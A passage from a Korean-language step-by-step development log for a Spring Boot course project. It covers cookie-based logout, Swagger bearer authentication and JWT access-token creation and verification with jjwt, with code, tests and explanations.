- prod 프로필은 `application-prod.yaml` 이 없어 데이터소스 설정이 없습니다. 위 확인은 메모리 H2 로 띄웠습니다(스프링 부트가 클래스패스의 H2 로 자동 구성).

**남은 문제**
- 로그아웃이 없다. apiKey 쿠키는 HttpOnly 라 브라우저 JS 로 지울 수 없다 → 043

**확인**
- `./gradlew test` — 73개 통과 (AppConfigTest 1개 추가)
- bootRun dev / prod 비교 (위 캡처)

## 043 · 로그아웃 (쿠키 삭제)

> 변경분: [`042...043`](https://github.com/zoek1211/auth/compare/042...043) · 강의 55~56강 · 강사 [`055`](https://github.com/jhs512/p-14181-2/tree/055), [`055-2`](https://github.com/jhs512/p-14181-2/tree/055-2)

apiKey 쿠키는 **HttpOnly**(036)라서 브라우저의 자바스크립트로는 읽지도 **지우지도** 못합니다. 그래서 로그아웃은 서버가 해야 합니다.
서버가 브라우저의 쿠키를 직접 지울 방법은 없으니, **같은 이름·같은 Path 의 쿠키를 "지금 만료"로** 내려보내 덮어씁니다.

**바꾼 점**
- [`ApiV1MemberController.logout`](https://github.com/zoek1211/auth/blob/043/src/main/java/com/back/domain/member/member/controller/ApiV1MemberController.java) — `DELETE /api/v1/members/logout` → 200-1 `로그아웃 되었습니다.` (인증 불필요)
- [`Rq.deleteCookie(name)`](https://github.com/zoek1211/auth/blob/043/src/main/java/com/back/global/rq/Rq.java) — 빈 값, `Path=/`, `HttpOnly`, `setMaxAge(0)`
- 테스트 2개: t16 로그아웃 응답 쿠키(강사 `055` 의 t6), t17 로그인 → 로그아웃 → 그 쿠키로는 401-1 (강의에 없음)
- Postman: 맨 끝에 `로그아웃` 폴더(로그아웃 + 로그아웃 후 내 정보 401-1). 로그아웃은 콜렉션 변수 `apiKey` 를 비운다 (강의의 Post Response Script)

**핵심 코드**

```java
// ApiV1MemberController (043)
@DeleteMapping("/logout")
public RsData<Void> logout() {
    rq.deleteCookie("apiKey");     // 인증(getActor)은 안 한다: 쿠키가 이미 무효여도 로그아웃은 되어야 한다

    return new RsData<>("200-1", "로그아웃 되었습니다.");
}
```

```java
// Rq (043)
public void deleteCookie(String name) {
    Cookie cookie = new Cookie(name, "");
    cookie.setPath("/");          // 만들 때와 같은 Path 여야 "같은 쿠키" — 다르면 쿠키가 하나 더 생길 뿐
    cookie.setHttpOnly(true);
    cookie.setMaxAge(0);          // 수명 0초 → 받자마자 삭제

    resp.addCookie(cookie);
}
```

**실행 확인** — curl 의 쿠키 저장소(`-c jar.txt`)를 브라우저처럼 쓴다

![로그인으로 쿠키 생성 → 내 정보 200 → 로그아웃 Set-Cookie(Expires 1970) → 쿠키 사라짐 → 401-1](docs/images/curl-logout.png)

**56강: Swagger UI 에서 로그인·로그아웃** — 쿠키 인증이라 Swagger UI(같은 출처의 브라우저 페이지)에서도 됩니다.
로그인을 실행하면 브라우저에 `apiKey` 쿠키가 생기고, 글 작성이 그 쿠키로 인증되고, 로그아웃을 실행하면 쿠키가 사라집니다.
(agent-browser `cookies get`: 로그인 후 `apiKey=user1` → 로그아웃 후 비어 있음)

![Swagger UI 에서 DELETE /logout 실행 → 200-1, Response headers 에 set-cookie 가 안 보인다](docs/images/swagger-logout.png)

**코드 읽기**
- **`Max-Age=0` 이 아니라 `Expires=Thu, 01 Jan 1970`?** 강의 화면은 `Max-Age=0` 인데 이 저장소(Spring Boot 4.2 의 Tomcat)는 같은 `setMaxAge(0)` 을 **과거 날짜의 Expires** 로 씁니다.
  뜻은 같습니다: "이미 만료됐다" → 브라우저가 지웁니다. 그래서 MockMvc 테스트는 `getMaxAge() == 0`(서버가 정한 값)을, Postman 테스트는 `Max-Age=0` **또는** 1970년 `Expires` 를 확인합니다.
  (Postman 테스트를 처음에 `Max-Age=0` 으로 썼다가 실제 헤더를 보고 고쳤습니다)
- **Swagger UI 의 Response headers 에 `set-cookie` 가 없는 이유**: `Set-Cookie` 는 브라우저가 자바스크립트에 보여주지 않는 헤더(forbidden response header)입니다. Swagger UI 도 자바스크립트라 못 봅니다. 쿠키는 브라우저가 알아서 처리합니다.
- **왜 인증 없이?** 강사 코드와 같습니다. 쿠키의 apiKey 가 이미 틀렸거나 없어도 "쿠키를 지워라"는 응답은 해가 없고, 오히려 그런 상태를 정리하는 데 필요합니다.
- **로그아웃해도 apiKey 자체는 그대로**입니다. 브라우저의 쿠키만 없어집니다. 앱처럼 apiKey 를 따로 저장해 둔 클라이언트는 계속 그 키로 요청할 수 있습니다. (서버 쪽 폐기는 범위 밖)
- **Postman**: 로그아웃이 콜렉션 변수 `apiKey` 를 비우므로 뒤에 오는 글·댓글 요청이 깨집니다 → **콜렉션 맨 끝** 폴더에 두었습니다. 로그아웃 응답이 Postman 쿠키 저장소의 쿠키도 지우므로,
  뒤따르는 "로그아웃 후 내 정보"는 V3 의 "인증 없음" 요청과 달리 Pre-request 로 쿠키를 지우지 않아도 401-1 입니다.

**남은 문제**
- Swagger UI 는 쿠키로만 인증할 수 있다. 앱 방식(`Authorization` 헤더)을 Swagger 에서 시험할 방법이 없다 → 044
- `setCookie` 와 `deleteCookie` 가 거의 같은 코드 → 045

**확인**
- `./gradlew test` — 75개 통과 (2개 추가)
- Postman CLI 2회 연속 — requests 21 · assertions 23 · failed 0

## 044 · Swagger Authorize 버튼 (@SecurityScheme)

> 변경분: [`043...044`](https://github.com/zoek1211/auth/compare/043...044) · 강의 57~58강 · 강사 [`057`](https://github.com/jhs512/p-14181-2/tree/057), [`057-2`](https://github.com/jhs512/p-14181-2/tree/057-2)

56강(043)까지 Swagger UI 에서는 **쿠키로만** 인증할 수 있었습니다. 앱 방식인 `Authorization: Bearer ...` 헤더를 넣을 칸이 없습니다.
`@SecurityScheme` 으로 문서에 "이 API 는 Bearer 헤더로 인증한다"를 적으면 Swagger UI 에 **Authorize** 버튼이 생깁니다.

**바꾼 점**
- [`SpringDocConfig`](https://github.com/zoek1211/auth/blob/044/src/main/java/com/back/global/springDoc/SpringDocConfig.java) — `@SecurityScheme(name = "bearerAuth", type = HTTP, scheme = "bearer", bearerFormat = "JWT")` (057)
- 회원·글·댓글 컨트롤러 — `@SecurityRequirement(name = "bearerAuth")` (057-2)
- [`SpringDocConfigTest`](https://github.com/zoek1211/auth/blob/044/src/test/java/com/back/global/springDoc/SpringDocConfigTest.java) (신규) — `/v3/api-docs/apiV1` JSON 에 `securitySchemes.bearerAuth` 와 API 별 `security`

**핵심 코드**

```java
// SpringDocConfig (044) — 문서 전체: "bearerAuth 라는 인증 방식이 있다"
@SecurityScheme(
        name = "bearerAuth",             // @SecurityRequirement 가 이 이름으로 참조
        type = SecuritySchemeType.HTTP,  // Authorization 헤더 방식
        scheme = "bearer",               // → "Authorization: Bearer <입력값>"
        bearerFormat = "JWT"             // 표시용 설명. 지금은 apiKey 를 넣는다
)
public class SpringDocConfig { ... }
```

```java
// ApiV1PostController (044) — 이 컨트롤러의 API 는 bearerAuth 를 쓴다 (자물쇠 아이콘)
@Tag(name = "ApiV1PostController", description = "API 글 컨트롤러")
@SecurityRequirement(name = "bearerAuth")
public class ApiV1PostController { ... }
```

**실행 확인** — Authorize 에 `user1`(041 덕분에 apiKey = username) → 글 작성. 쿠키가 **없는** 브라우저에서 헤더만으로 201

![Swagger UI Authorize 대화상자: bearerAuth (http, Bearer), Value 에 user1](docs/images/swagger-authorize.png)

![글 작성 실행: curl 에 Authorization: Bearer user1, 응답 201-1 authorName 유저1](docs/images/swagger-write-bearer.png)

**코드 읽기**
- **두 어노테이션의 역할 분담**: `@SecurityScheme` = "어떤 인증 방식이 있다"(정의, 문서에 1번), `@SecurityRequirement` = "이 API 는 그 방식을 쓴다"(적용, 컨트롤러·메서드마다).
  정의만 하면 Authorize 버튼은 생기지만 요청에 헤더가 붙지 않습니다. OpenAPI JSON 으로 보면 `components.securitySchemes` 와 각 API 의 `security` 입니다. (테스트가 이 둘을 확인)
- **입력값에 `Bearer ` 를 쓰지 않는다**: `scheme = "bearer"` 라서 Swagger UI 가 `Bearer ` 를 붙여 줍니다. `Bearer user1` 이라고 입력하면 `Bearer Bearer user1` → 401-3.
- **`bearerFormat = "JWT"`** 는 문서에 표시되는 설명일 뿐 검증하지 않습니다. 강사 코드와 맞췄고, 3부(060~)에서 실제로 JWT 를 쓰게 됩니다.
- **회원 컨트롤러 전체에 붙였다**: 가입·로그인·로그아웃은 인증이 필요 없지만 자물쇠가 붙습니다(헤더를 보내도 서버가 안 볼 뿐). 강사 코드와 같습니다. 필요한 메서드에만 붙이는 방법도 있습니다.
- **58강(설명)**: 글 쓰기 요청이 인증되는 시나리오 — 헤더가 있으면 헤더, 없으면 쿠키(037). Swagger UI 는 같은 출처라 쿠키도 자동으로 붙으므로, Authorize 와 쿠키가 **둘 다** 있으면 헤더가 이깁니다.

**남은 문제**
- `Rq.setCookie` 와 `Rq.deleteCookie` 가 거의 같은 코드 (Path·HttpOnly 를 두 곳에서 관리) → 045

**확인**
- `./gradlew test` — 76개 통과 (SpringDocConfigTest 1개 추가)
- bootRun → Swagger UI Authorize `user1` → 글 작성 201-1 (쿠키 없음)

## 045 · 쿠키 삭제 리팩토링 (setCookie 빈 값 = 삭제)

> 변경분: [`044...045`](https://github.com/zoek1211/auth/compare/044...045) · 강의 59강 · 강사 [`059`](https://github.com/jhs512/p-14181-2/tree/059)

043 의 `deleteCookie` 는 `setCookie` 와 거의 같은 코드(`Path=/`, `HttpOnly`)를 따로 갖고 있습니다.
삭제 쿠키는 **생성 쿠키와 Path 가 같아야** 지워지므로, 한쪽만 고치면 로그아웃이 조용히 실패합니다. "빈 값으로 setCookie = 삭제"로 합칩니다.

**바꾼 점**
- [`Rq.setCookie`](https://github.com/zoek1211/auth/blob/045/src/main/java/com/back/global/rq/Rq.java) — `null` 은 `""` 로, 값이 비어 있으면 `setMaxAge(0)`
- `Rq.deleteCookie(name)` — `setCookie(name, null)` 한 줄
- [`RqTest`](https://github.com/zoek1211/auth/blob/045/src/test/java/com/back/global/rq/RqTest.java) t7 (강의에 없음) — 값 있음 = 세션 쿠키(`maxAge -1`), `null`·`""`·`deleteCookie` = `maxAge 0`, 모두 `Path=/`·`HttpOnly`

**핵심 코드**

```java
// Rq (045)
public void setCookie(String name, String value) {
    if (value == null) value = "";        // "값 없음"을 한 가지로

    Cookie cookie = new Cookie(name, value);
    cookie.setPath("/");
    cookie.setHttpOnly(true);

    if (value.isBlank()) {                // 값이 없다 = 지워라
        cookie.setMaxAge(0);
    }

    resp.addCookie(cookie);
}

public void deleteCookie(String name) {
    setCookie(name, null);                // 쿠키 규칙은 setCookie 한 곳에만
}
```

**실행 확인** — 테스트를 먼저 044 코드에 돌려 실패를 보고, 바꾼 뒤 통과

![RqTest t7: 044 코드에서 FAILED(값이 null), 045 에서 BUILD SUCCESSFUL](docs/images/rqtest-cookie.png)

**코드 읽기**
- **왜 MockMvc 가 아니라 RqTest?** 로그아웃 테스트(t16·t17)는 `deleteCookie` 만 지나갑니다. `setCookie(name, null)` 이라는 **새 계약**은 컨트롤러로는 드러나지 않아서 Rq 를 직접 불렀습니다.
  `Rq` 의 `resp` 도 `req` 처럼 프록시라(048) `RequestContextHolder` 에 `ServletRequestAttributes(요청, 응답)` 을 넣으면 그 응답에 쿠키가 쌓입니다.
- **`maxAge == -1`**: `Max-Age` 를 주지 않은 쿠키. 브라우저를 완전히 닫으면 사라지는 **세션 쿠키**입니다. (59강의 쿠키 만료기간)

  | 종류 | 설정 | 언제 사라지나 | 예 |
  |---|---|---|---|
  | 세션 쿠키 | `Max-Age`/`Expires` 없음 | 브라우저를 완전히 닫을 때 | 자동 로그인 없는 로그인 — **지금 apiKey 쿠키** |
  | 영구 쿠키 | `Max-Age=86400` 등 | 지정한 시간이 지날 때 (브라우저를 껐다 켜도 유지) | 자동 로그인, 장바구니 |
  | (삭제) | `Max-Age=0` / 과거 `Expires` | 받자마자 | 로그아웃 |

- 동작은 그대로입니다. 로그아웃 응답 헤더는 043 과 같고(`apiKey=; Expires=Thu, 01 Jan 1970 ...; Path=/; HttpOnly`), Postman 로그아웃 테스트도 그대로 통과합니다.

**남은 문제** — 2부(HTTP ONLY 쿠키) 끝. 3부로
- 인증이 필요한 **모든 요청**이 `SELECT ... FROM member WHERE api_key = ?` 를 실행한다 (61~62강) → 3부(046~): JWT 액세스 토큰

**확인**
- `./gradlew test` — 77개 통과 (RqTest t7 추가)
- Postman CLI — requests 21 · assertions 23 · failed 0 (로그아웃 Set-Cookie 동일)

## 3부 · Access Token(JWT) — 왜 JWT 인가 (60~63강)

60~63강은 설명 강의입니다(코드 변경 없음). 3부의 목표를 먼저 정리합니다.

**지금 구조의 문제 (61~62강)** — 인증이 필요한 요청은 **매번** apiKey 로 회원을 조회합니다. 나쁜 방식은 아니지만, 요청이 많아지면 DB 가 병목이 됩니다.

![인증 요청 3번 → member 조회 SELECT 3번, 글 작성은 SELECT + INSERT](docs/images/sql-apikey-select.png)

**위조지폐 체크 비유 (63강)**

| 방법 | 지폐 | 이 저장소 |
|---|---|---|
| 1 (느림) | 일련번호로 한국은행 DB 조회 | **apiKey** — `SELECT ... WHERE api_key = ?` |
| 2 (빠름) | 전문가가 지폐 상태만 보고 판단 | **accessToken(JWT)** — 시크릿 키로 서명을 확인, DB 불필요 |

**JWT 가 필요한 이유, 3단계 (63강)**
1. `{id: 1}` 을 토큰으로 준다 → 정보가 부족해서 결국 SELECT 가 필요
2. `{id: 1, username: "admin", name: "홍", ...}` → SELECT 는 필요 없지만, **클라이언트가 조작했는지 알 수 없다** (`id: 2` 로 바꿔 보내면?)
3. **JWT = JSON + 서명** → 서버만 아는 시크릿 키로 만든 서명이 붙어서, 한 글자만 바꿔도 서명이 맞지 않는다. 대신 **시크릿 키가 유출되면 끝**이다.

서명은 편지(JSON)에 찍는 **인장**입니다. 내용을 숨기지는 않고, "보낸 사람이 맞고 뜯어 고치지 않았다"를 증명합니다.

**액세스 토큰과 리프레시 토큰 (60강)** — apiKey 는 버리지 않고 **리프레시 토큰** 역할로 계속 씁니다.

| 구분 | 액세스 토큰 (JWT) | 리프레시 토큰 (지금의 apiKey) |
|---|---|---|
| 수명 | 짧음 (15분~1시간, 이 저장소 20분 → 051) | 김 (원하는 만큼) |
| 폐기 | 불가능 (발급하면 만료까지 유효) | 가능 (서버 DB 에서 바꾸면 끝) |
| 검증 | 시크릿 키로 서명 확인 (Stateless, DB 없음) | DB 조회 |
| 용도 | API 요청 인증 | 새 액세스 토큰 발급 (이것으로도 인증 가능) |

→ 3부의 순서: JWT 를 **만들고**(046~048) → **읽고**(049~050) → 설정으로 빼고(051) → 로그인 때 **발급**(052) → 인증 때 **먼저 본다**(053)

## 046 · jjwt + AuthTokenService + JWT 생성

> 변경분: [`045...046`](https://github.com/zoek1211/auth/compare/045...046) · 강의 64~65강 · 강사 [`064`](https://github.com/jhs512/p-14181-2/tree/064), [`065`](https://github.com/jhs512/p-14181-2/tree/065)

JWT 라이브러리 **jjwt** 를 추가하고, 빈 `AuthTokenService` 와 테스트를 만들어 jjwt 를 **직접** 써 봅니다. (유틸로 감싸는 것은 047)

**바꾼 점**
- [`build.gradle.kts`](https://github.com/zoek1211/auth/blob/046/build.gradle.kts) — `jjwt-api` (implementation), `jjwt-impl`·`jjwt-jackson` (runtimeOnly), 0.13.0
- [`AuthTokenService`](https://github.com/zoek1211/auth/blob/046/src/main/java/com/back/domain/member/member/service/AuthTokenService.java) (신규, 빈 서비스) — 왜 필요한지, 누가 쓰는지 Javadoc
- [`AuthTokenServiceTest`](https://github.com/zoek1211/auth/blob/046/src/test/java/com/back/domain/member/member/service/AuthTokenServiceTest.java) (신규) — t1 서비스 존재, t2 jjwt 로 `{name: "Paul", age: 23}` JWT 생성 (+ 3조각인지 확인)

**핵심 코드**

```java
// AuthTokenServiceTest.t2 (046) — JWT 생성에 필요한 것: 서명키, 알고리즘, 클레임, iat, exp (64강)
SecretKey secretKey = Keys.hmacShaKeyFor(keyBytes);   // 72바이트 → HS512 (256비트 미만이면 WeakKeyException)

Date issuedAt = new Date();
Date expiration = new Date(issuedAt.getTime() + expireMillis);

String jwt = Jwts.builder()
        .claims(Map.of("name", "Paul", "age", 23))   // 내용 (payload)
        .issuedAt(issuedAt)                           // "iat"
        .expiration(expiration)                       // "exp"
        .signWith(secretKey)                          // 서명
        .compact();                                   // "헤더.페이로드.서명"
```

**실행 확인** — 테스트가 출력한 JWT 를 키 없이 디코딩 (온라인 디코더 대신 로컬 스크립트)

![JWT 3조각, 헤더 alg HS512, 페이로드 age·name·iat·exp 가 키 없이 보인다](docs/images/jwt-decode.png)

**코드 읽기**
- **의존성 3개인 이유**: 코드는 `jjwt-api` 의 인터페이스(`Jwts`, `Keys`)만 봅니다. 구현(`jjwt-impl`)과 JSON 직렬화(`jjwt-jackson`)는 실행 때만 필요해서 `runtimeOnly` — 구현 클래스를 실수로 import 할 수 없습니다.
  (참고: `jjwt-jackson` 은 Jackson 2 를 씁니다. Spring Boot 4 의 기본 Jackson 3 와 패키지가 달라 함께 있어도 충돌하지 않습니다)
- **알고리즘은 키 길이로**: `signWith(key)` 에 알고리즘을 따로 주지 않으면 jjwt 가 키 길이로 고릅니다. 72바이트 = 576비트 ≥ 512 → **HS512** (헤더의 `alg`).
- **JWT 는 암호화가 아니다 (65강)**: 앞의 두 조각은 Base64URL **인코딩**이라 누구나 읽습니다. 강의는 [jwt.is](https://jwt.is/) 같은 디코더에 붙여 보는데, 같은 일을 로컬에서 했습니다.
  디코더에 시크릿 키까지 넣으면 "Valid secret" — 이 키로 서명됐고 만료되지 않았다는 뜻입니다. (049 의 `isValid` 가 같은 일을 합니다)
- **`iat`·`exp` 는 초 단위** 숫자(1970-01-01 기준). 위 토큰은 `exp - iat = 31536000` = 365일.
- `@Transactional` 은 강사 테스트와 맞췄습니다. 지금은 DB 를 안 쓰지만 068 부터 회원을 조회합니다.

**남은 문제**
- 테스트 안에 jjwt 빌더 코드가 그대로 있다. 서비스에서 쓰려면 매번 이 코드를 써야 한다 → 047 `Ut.jwt.toString`

**확인**
- `./gradlew test` — 79개 통과 (AuthTokenServiceTest 2개 추가)

## 047 · Ut.jwt.toString

> 변경분: [`046...047`](https://github.com/zoek1211/auth/compare/046...047) · 강의 66강 · 강사 [`066`](https://github.com/jhs512/p-14181-2/tree/066)

046 의 jjwt 빌더 코드를 `Ut.jwt.toString(secret, expireSeconds, body)` 한 줄로 감쌉니다.

**바꾼 점**
- [`Ut`](https://github.com/zoek1211/auth/blob/047/src/main/java/com/back/standard/util/Ut.java) (신규, `com.back.standard.util`) — 중첩 클래스 `Ut.jwt` 의 `toString`
- [`AuthTokenServiceTest`](https://github.com/zoek1211/auth/blob/047/src/test/java/com/back/domain/member/member/service/AuthTokenServiceTest.java) — `secret`·`expireSeconds` 를 필드로, t3 `Ut.jwt.toString` 으로 생성

**핵심 코드**

```java
// Ut.jwt (047)
public static String toString(String secret, int expireSeconds, Map<String, Object> body) {
    ClaimsBuilder claimsBuilder = Jwts.claims();
    for (Map.Entry<String, Object> entry : body.entrySet())
        claimsBuilder.add(entry.getKey(), entry.getValue());
    Claims claims = claimsBuilder.build();

    Date issuedAt = new Date();
    Date expiration = new Date(issuedAt.getTime() + 1000L * expireSeconds);   // 1000L: int 오버플로 방지

    SecretKey secretKey = Keys.hmacShaKeyFor(secret.getBytes(StandardCharsets.UTF_8));

    return Jwts.builder()
            .claims(claims).issuedAt(issuedAt).expiration(expiration)
            .signWith(secretKey)
            .compact();
}
```

```java
// AuthTokenServiceTest.t3 (047) — 사용하는 쪽
String jwt = Ut.jwt.toString(secret, expireSeconds, Map.of("name", "Paul", "age", 23));
```

**코드 읽기**
- **레이어 (65강 설계)**: `MemberService` → `AuthTokenService` → `Ut.jwt` → jjwt. jjwt 를 아는 곳은 `Ut.jwt` 하나뿐이라 라이브러리를 바꾸거나 버전업할 때 고칠 곳이 한 곳입니다.
- **`standard` 패키지**: 회원·글 같은 **도메인을 모르는** 코드. 시크릿·만료·내용을 모두 파라미터로 받아서 다른 프로젝트에 그대로 가져가도 됩니다. 시크릿을 어디서 읽을지는 위 레이어(`AuthTokenService`)가 정합니다(051).
- **`Ut.jwt` 소문자**: 자바 관례(클래스는 대문자)와 다르지만 `Ut.jwt.toString(...)` 이 "유틸의 jwt 기능"으로 읽히게 하는 강사 스타일을 따랐습니다.
- **`1000L * expireSeconds`**: `1000 * expireSeconds` 는 int 곱셈이라 약 24.8일(2^31 ms)을 넘으면 음수로 넘칩니다. `L` 하나로 long 곱셈이 됩니다. 1년짜리 테스트 토큰이 바로 그 경우입니다.
- **`getBytes(UTF_8)`**: 강사 코드는 `secret.getBytes()` — JVM 기본 문자셋을 씁니다. 지금 시크릿은 ASCII 라 결과가 같지만, 서버마다 서명이 달라지는 일을 막으려고 명시했습니다. (SPEC-V4 Open Question 5)

**남은 문제**
- 아직 "회원용" 토큰이 없다. 액세스 토큰에는 누구인지(id, username)가 들어 있어야 한다 → 048

**확인**
- `./gradlew test` — 80개 통과 (t3 추가)

## 048 · AuthTokenService.genAccessToken

> 변경분: [`047...048`](https://github.com/zoek1211/auth/compare/047...048) · 강의 67~68강 · 강사 [`068`](https://github.com/jhs512/p-14181-2/tree/068)

**67강(설명)**: 액세스 토큰 안에는 **회원 정보**가 들어 있어야 합니다. 그래야 서버가 토큰만 보고 "누구의 요청인지" 압니다.

| | 로그인 시 발급 | 글 작성 시 | SQL |
|---|---|---|---|
| apiKey | `SELECT`(로그인) → apiKey 응답 | apiKey 로 회원 `SELECT` → 글 `INSERT` | 글 작성에 2번 |
| accessToken | `SELECT`(로그인) → JWT 응답 | JWT 서명 확인 → payload 의 id·username 으로 작성자 → 글 `INSERT` | 글 작성에 **1번** |

그래서 회원용 토큰을 만드는 `genAccessToken(member)` 을 추가합니다. payload = `{id, username}`.

**바꾼 점**
- [`AuthTokenService.genAccessToken(member)`](https://github.com/zoek1211/auth/blob/048/src/main/java/com/back/domain/member/member/service/AuthTokenService.java) — `Ut.jwt.toString(시크릿, 1년, {id, username})` (시크릿·만료는 임시로 코드에, 051 에서 설정 파일로)
- [`AuthTokenServiceTest`](https://github.com/zoek1211/auth/blob/048/src/test/java/com/back/domain/member/member/service/AuthTokenServiceTest.java) t4 — user1 의 액세스 토큰 생성

**핵심 코드**

```java
// AuthTokenService (048)
public String genAccessToken(Member member) {
    int id = member.getId();                 // 강사: long. 엔티티 id 가 int 라서 int
    String username = member.getUsername();

    return Ut.jwt.toString(
            "abcdefghijklmnopqrstuvwxyz1234567890abcdefghijklmnopqrstuvwxyz1234567890",   // 임시 → 051
            60 * 60 * 24 * 365,                                                            // 임시 → 051
            Map.of("id", id, "username", username)
    );
}
```

**실행 확인** — t4 가 만든 user1 의 액세스 토큰을 디코딩

![액세스 토큰 payload: id 3, username user1, iat, exp](docs/images/jwt-access-token.png)

**코드 읽기**
- **왜 id 와 username 둘 다?** id 하나면 회원을 특정할 수는 있지만, 화면에 "user1" 을 보이려면 결국 SELECT 가 필요합니다(63강 1단계). 필요한 만큼 넣되 민감한 정보는 넣지 않습니다.
  더 넣을수록 토큰이 길어지고(모든 요청에 실림), 회원 정보가 바뀌어도 토큰은 만료 전까지 옛 값을 들고 있다는 점도 고려합니다.
- **`int id`**: JWT payload 는 JSON 이라 숫자는 꺼낼 때 크기에 맞는 타입(작으면 `Integer`)으로 돌아옵니다. 엔티티 id 가 `int` 이므로 처음부터 `int` 로 넣어야 072 의 `(int) payload.get("id")` 와 테스트 비교가 자연스럽습니다.
- **시크릿이 코드에** 있습니다. 소스가 공개되면 누구나 user1 토큰을 위조할 수 있습니다 → 051 에서 설정 파일로. (운영이라면 설정 파일도 저장소 밖으로)

**남은 문제**
- 만들기만 하고 **검증·해석**을 못 한다. 받은 JWT 가 우리 키로 서명됐는지, 안에 누가 들어 있는지 → 049

**확인**
- `./gradlew test` — 81개 통과 (t4 추가)

## 049 · JWT 검증·payload 추출 (Ut.jwt.isValid / payload)

> 변경분: [`048...049`](https://github.com/zoek1211/auth/compare/048...049) · 강의 69~71강 · 강사 [`069`](https://github.com/jhs512/p-14181-2/tree/069), [`070`](https://github.com/jhs512/p-14181-2/tree/070), [`071`](https://github.com/jhs512/p-14181-2/tree/071)

받은 JWT 가 **우리 키로 서명됐고 만료되지 않았는지** 확인하고(`isValid`), 안의 내용을 꺼냅니다(`payload`).
69강에서 jjwt 파서를 직접 써 보고, 70·71강에서 `Ut.jwt` 로 감쌉니다. 강사의 태그 3개를 커밋 하나로 묶었습니다.

**바꾼 점**
- [`Ut.jwt`](https://github.com/zoek1211/auth/blob/049/src/main/java/com/back/standard/util/Ut.java)
  - `payload(secret, jwtStr)` — 유효하면 클레임을 `Map` 으로, 아니면 `null` (071)
  - `isValid(secret, jwtStr)` — `payload(...) != null` (070)
- [`AuthTokenServiceTest`](https://github.com/zoek1211/auth/blob/049/src/test/java/com/back/domain/member/member/service/AuthTokenServiceTest.java)
  - t2 jjwt 파서로 payload 추출 (069), t3 `isValid`·`payload` (070·071)
  - **t5 (강의에 없음)** — 다른 키로 서명 / payload 바꿔치기 / 만료 / 형식 오류 / 빈 값 / null → 모두 무효

**핵심 코드**

```java
// Ut.jwt (049)
public static boolean isValid(String secret, String jwtStr) {
    return payload(secret, jwtStr) != null;
}

public static Map<String, Object> payload(String secret, String jwtStr) {
    SecretKey secretKey = Keys.hmacShaKeyFor(secret.getBytes(StandardCharsets.UTF_8));

    try {
        Claims claims = Jwts.parser()
                .verifyWith(secretKey)        // 이 키로 서명을 다시 계산해 비교
                .build()
                .parseSignedClaims(jwtStr)    // 서명 불일치·만료·형식 오류면 JwtException
                .getPayload();

        return new LinkedHashMap<>(claims);   // jjwt 타입(Claims) 대신 평범한 Map 으로
    } catch (JwtException | IllegalArgumentException e) {
        return null;
    }
}
```

```java
// AuthTokenServiceTest.t5 (049) — payload 만 바꿔치기: 서명은 원래 것 그대로
String[] parts = jwt.split("\\.");
String tamperedPayload = Base64.getUrlEncoder().withoutPadding()
        .encodeToString("{\"id\":1,\"username\":\"admin\"}".getBytes(StandardCharsets.UTF_8));
String tampered = parts[0] + "." + tamperedPayload + "." + parts[2];

String expired = Ut.jwt.toString(secret, -1, ...);   // 만료시간을 과거로 → sleep 없이 만료 토큰

for (String invalid : new String[]{forged, tampered, expired, "abc.def.ghi", "", null}) {
    assertThat(Ut.jwt.isValid(secret, invalid)).isFalse();
    assertThat(Ut.jwt.payload(secret, invalid)).isNull();
}
```

**실행 확인**

![AuthTokenServiceTest 5개 통과: payload 추출, isValid, 무효 토큰 6가지](docs/images/authtoken-test-verify.png)

**코드 읽기**
- **서명 검증 = 다시 계산해서 비교**: 서버는 `헤더.페이로드` 를 자기 시크릿으로 다시 서명해 보고, 토큰의 세 번째 조각과 같은지 봅니다.
  payload 를 `id: 1` 로 바꾸면 계산 결과가 달라져서 무효 — 이것이 63강 3단계 "JSON + 서명" 의 실체입니다. 서명을 새로 만들려면 시크릿이 필요합니다.
- **위조 토큰도 공격자의 키로는 유효**합니다(t5 마지막 줄). "누가 서명했나"가 아니라 "**우리 키로** 서명했나"를 보는 것이고, 그래서 시크릿 유출 = 아무 회원으로나 토큰을 만들 수 있음입니다.
- **만료도 검증에 포함**: `parseSignedClaims` 는 `exp` 가 지났으면 `ExpiredJwtException` 을 던집니다. 만료를 따로 비교하는 코드를 쓰지 않아도 됩니다.
- **강사 코드와 다른 점** (SPEC-V4 Open Question 4)
  - `catch (Exception e)` → `catch (JwtException | IllegalArgumentException e)`. jjwt 의 검증 실패와 null·빈 문자열만 "무효"로 보고, 그 밖의 예외(코드 버그)는 숨기지 않습니다. 결과는 같습니다.
  - 강사는 `isValid` 와 `payload` 가 각자 파싱합니다. 같은 판단을 두 곳에 두면 어긋날 수 있어 `isValid` 가 `payload` 를 부르게 했습니다.
- **`containsAllEntriesOf`**: 꺼낸 payload 에는 `iat`·`exp` 가 더 있어서 `isEqualTo` 로는 비교할 수 없습니다. "넣은 것은 모두 들어 있다"로 확인합니다.

**남은 문제**
- `Ut.jwt.payload` 는 범용이라 `iat`·`exp` 까지 다 준다. 회원 인증에 필요한 것은 `{id, username}` 뿐 → 050 `AuthTokenService.payload`

**확인**
- `./gradlew test` — 82개 통과 (t5 추가, t2·t3 확장)

## 050 · AuthTokenService.payload

> 변경분: [`049...050`](https://github.com/zoek1211/auth/compare/049...050) · 강의 72강 · 강사 [`072`](https://github.com/jhs512/p-14181-2/tree/072)

`Ut.jwt.payload` 는 범용이라 `iat`·`exp` 까지 모든 클레임을 줍니다. 회원 인증에 필요한 `{id, username}` 만 골라 주는 서비스 메서드를 만듭니다.

**바꾼 점**
- [`AuthTokenService`](https://github.com/zoek1211/auth/blob/050/src/main/java/com/back/domain/member/member/service/AuthTokenService.java)
  - `secret`·`expireSeconds` 를 필드로 (만드는 키 = 검증하는 키)
  - `payload(accessToken)` — `{id, username}`, 무효면 null
- [`AuthTokenServiceTest`](https://github.com/zoek1211/auth/blob/050/src/test/java/com/back/domain/member/member/service/AuthTokenServiceTest.java) t4 — 만든 토큰에서 user1 의 id·username, 키는 그 둘뿐, 끝에 한 글자 붙이면 null

**핵심 코드**

```java
// AuthTokenService (050)
private final int expireSeconds = 60 * 60 * 24 * 365;
private final String secret = "abcdefghijklmnopqrstuvwxyz1234567890abcdefghijklmnopqrstuvwxyz1234567890";

public Map<String, Object> payload(String accessToken) {
    Map<String, Object> parsedPayload = Ut.jwt.payload(secret, accessToken);

    if (parsedPayload == null) return null;

    int id = (int) parsedPayload.get("id");          // JSON 숫자 → Integer (048 에서 int 로 넣었다)
    String username = (String) parsedPayload.get("username");

    return Map.of("id", id, "username", username);   // iat·exp 는 버린다
}
```

```java
// AuthTokenServiceTest.t4 (050)
